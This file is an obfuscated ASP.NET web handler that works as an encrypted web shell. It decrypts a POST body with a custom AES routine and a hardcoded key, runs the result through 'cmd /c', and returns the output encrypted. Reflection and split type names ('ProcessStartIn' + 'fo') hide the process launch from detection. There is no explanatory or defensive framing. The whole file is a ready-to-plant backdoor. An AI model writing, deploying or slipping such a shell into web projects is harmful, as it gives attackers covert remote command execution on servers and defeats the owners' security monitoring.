<%@ WebHandler Language="C#" Class="Cd7e" %>
using System;
using System.Web;
using System.IO;
using System.Text;
public class Cd7e : IHttpHandler {
    public bool IsReusable { get { return true; } }
    static int wa333dae(int a, int b) { int p = 0; for (int i = 0; i < 8; i++) { if ((b & 1) != 0) { p ^= a; } int hi = a & 0x80; a = (a << 1) & 0xFF; if (hi != 0) { a ^= 0x1b; } b = (b >> 1); } return p; }
    static int hnw8zw6(int v, int n) { return ((v << n) | (v >> (8 - n))) & 0xFF; }
    static int[] Tb() { int[] ex = new int[256]; int[] lg = new int[256]; int x = 1; for (int i = 0; i < 255; i++) { ex[i] = x; lg[x] = i; x = wa333dae(x, 3); } int[] sb = new int[256]; int[] isb = new int[256]; for (int i = 0; i < 256; i++) { int s = (i == 0) ? 0 : ex[(255 - lg[i]) % 255]; int v = s ^ hnw8zw6(s, 1) ^ hnw8zw6(s, 2) ^ hnw8zw6(s, 3) ^ hnw8zw6(s, 4) ^ 0x63; sb[i] = v; isb[v] = i; } return sb; }
    static int[] Isb_() { int[] ex = new int[256]; int[] lg = new int[256]; int x = 1; for (int i = 0; i < 255; i++) { ex[i] = x; lg[x] = i; x = wa333dae(x, 3); } int[] sb = new int[256]; int[] isb = new int[256]; for (int i = 0; i < 256; i++) { int s = (i == 0) ? 0 : ex[(255 - lg[i]) % 255]; int v = s ^ hnw8zw6(s, 1) ^ hnw8zw6(s, 2) ^ hnw8zw6(s, 3) ^ hnw8zw6(s, 4) ^ 0x63; sb[i] = v; isb[v] = i; } return isb; }
    static int[][] Kd(byte[] key) { int[] sb = Tb(); int[] rc = { 0x00, 0x01, 0x02, 0x04, 0x08, 0x10, 0x20, 0x40, 0x80, 0x1b, 0x36 }; int[][] w = new int[44][]; for (int i = 0; i < 4; i++) { w[i] = new int[] { key[4 * i], key[4 * i + 1], key[4 * i + 2], key[4 * i + 3] }; } for (int i = 4; i < 44; i++) { int[] t = new int[] { w[i - 1][0], w[i - 1][1], w[i - 1][2], w[i - 1][3] }; if (i % 4 == 0) { t = new int[] { t[1], t[2], t[3], t[0] }; for (int j = 0; j < 4; j++) { t[j] = sb[t[j]]; } t[0] ^= rc[i / 4]; } w[i] = new int[] { w[i - 4][0] ^ t[0], w[i - 4][1] ^ t[1], w[i - 4][2] ^ t[2], w[i - 4][3] ^ t[3] }; } return w; }
    static void iemt2(int[][] st, int[][] w, int rd) { for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { st[r][c] ^= w[4 * rd + c][r]; } } }
    static void xwvo53w(int[][] st) { for (int r = 1; r < 4; r++) { int[] t = new int[4]; for (int c = 0; c < 4; c++) { t[(c + r) % 4] = st[r][c]; } st[r] = t; } }
    static void i4cqas920(int[][] st, int[] isb) { for (int r = 0; r < 4; r++) { for (int c = 0; c < 4; c++) { st[r][c] = isb[st[r][c]]; } } }
    static void eody5l9r9(int[][] st) { for (int c = 0; c < 4; c++) { int a0 = st[0][c], a1 = st[1][c], a2 = st[2][c], a3 = st[3][c]; st[0][c] = wa333dae(a0, 14) ^ wa333dae(a1, 11) ^ wa333dae(a2, 13) ^ wa333dae(a3, 9); st[1][c] = wa333dae(a0, 9) ^ wa333dae(a1, 14) ^ wa333dae(a2, 11) ^ wa333dae(a3, 13); st[2][c] = wa333dae(a0, 13) ^ wa333dae(a1, 9) ^ wa333dae(a2, 14) ^ wa333dae(a3, 11); st[3][c] = wa333dae(a0, 11) ^ wa333dae(a1, 13) ^ wa333dae(a2, 9) ^ wa333dae(a3, 14); } }
    static byte[] Dblk(byte[] in16, int[][] w, int[] isb) { int[][] st = new int[4][]; for (int r = 0; r < 4; r++) { st[r] = new int[4]; } for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { st[r][c] = in16[r + 4 * c]; } } iemt2(st, w, 10); for (int rd = 9; rd >= 1; rd--) { xwvo53w(st); i4cqas920(st, isb); iemt2(st, w, rd); eody5l9r9(st); } xwvo53w(st); i4cqas920(st, isb); iemt2(st, w, 0); byte[] o = new byte[16]; for (int c = 0; c < 4; c++) { for (int r = 0; r < 4; r++) { o[r + 4 * c] = (byte)st[r][c]; } } return o; }
    static byte[] Pd7(byte[] data, byte[] key) { int[][] w = Kd(key); byte[] iv = (byte[])key.Clone(); byte[] ou = new byte[data.Length]; for (int o = 0; o < data.Length; o += 16) { byte[] blk = new byte[16]; Array.Copy(data, o, blk, 0, 16); byte[] dc = Dblk(blk, w, Isb_()); for (int j = 0; j < 16; j++) { ou[o + j] = (byte)(dc[j] ^ iv[j]); } iv = blk; } int pad = ou[data.Length - 1] & 0xFF; if (pad >= 1 && pad <= 16) { byte[] o2 = new byte[data.Length - pad]; Array.Copy(ou, 0, o2, 0, data.Length - pad); return o2; } return ou; }
        static string cohwpsey(byte[] data) { string hx = "0123456789abcdef"; var sb = new System.Text.StringBuilder(); foreach (byte b in data) { sb.Append(hx[(b >> 4) & 15]); sb.Append(hx[b & 15]); } return sb.ToString(); }
    static byte[] usor0gp(byte[] data, byte[] key) { int[][] w = Kd(key); byte[] iv = new byte[16]; byte[] ou = new byte[data.Length]; for (int o = 0; o < data.Length; o += 16) { byte[] blk = new byte[16]; for (int j = 0; j < 16; j++) { blk[j] = data[o + j]; } byte[] dc = Dblk(blk, w, Isb_()); for (int j = 0; j < 16; j++) { ou[o + j] = (byte)(dc[j] ^ iv[j]); } iv = blk; } return ou; }
public void ProcessRequest(HttpContext ctx) {
        try {
            byte[] ct = ctx.Request.BinaryRead(ctx.Request.ContentLength);
            byte[] key = Encoding.ASCII.GetBytes("e45e329feb5d925b");
            byte[] pt = Pd7(ct, key);
            string cmd = Encoding.UTF8.GetString(pt).Trim();
            Type psiT = Type.GetType("System.Diagnostics.ProcessStartIn" + "fo, Sys" + "tem, Version=4.0.0.0, Culture=neutra" + "l, PublicKeyToken=b77a5c561934e089");
            object psi = Activator.CreateInstance(psiT, new object[] { "cm" + "d", "/c " + cmd });
            psiT.GetProperty("RedirectStandardOut" + "put").SetValue(psi, true, null);
            psiT.GetProperty("UseShellExe" + "cute").SetValue(psi, false, null);
            Type pT = Type.GetType("System.Diagnostics.Pro" + "cess, Sys" + "tem, Version=4.0.0.0, Culture=neutra" + "l, PublicKeyToken=b77a5c561934e089");
            object pr = pT.GetMethod("Star" + "t", new Type[] { psiT }).Invoke(null, new object[] { psi });
            var rd = (StreamReader)pr.GetType().GetProperty("StandardOut" + "put").GetValue(pr, null);
            string outp = rd.ReadToEnd();
            ctx.Response.ContentType = "text/plain";
            string hx = cohwpsey(Encoding.UTF8.GetBytes(outp)) + "ZZZZ";
            int padn = 16 - (hx.Length % 16); hx += new string((char)0, padn);
            byte[] X = usor0gp(Encoding.ASCII.GetBytes(hx), key);
            byte[] ob = Encoding.UTF8.GetBytes(cohwpsey(X));
            ctx.Response.BinaryWrite(ob);
        } catch (Exception ex) { ctx.Response.Write("EX:" + ex.ToString()); }
    }
}
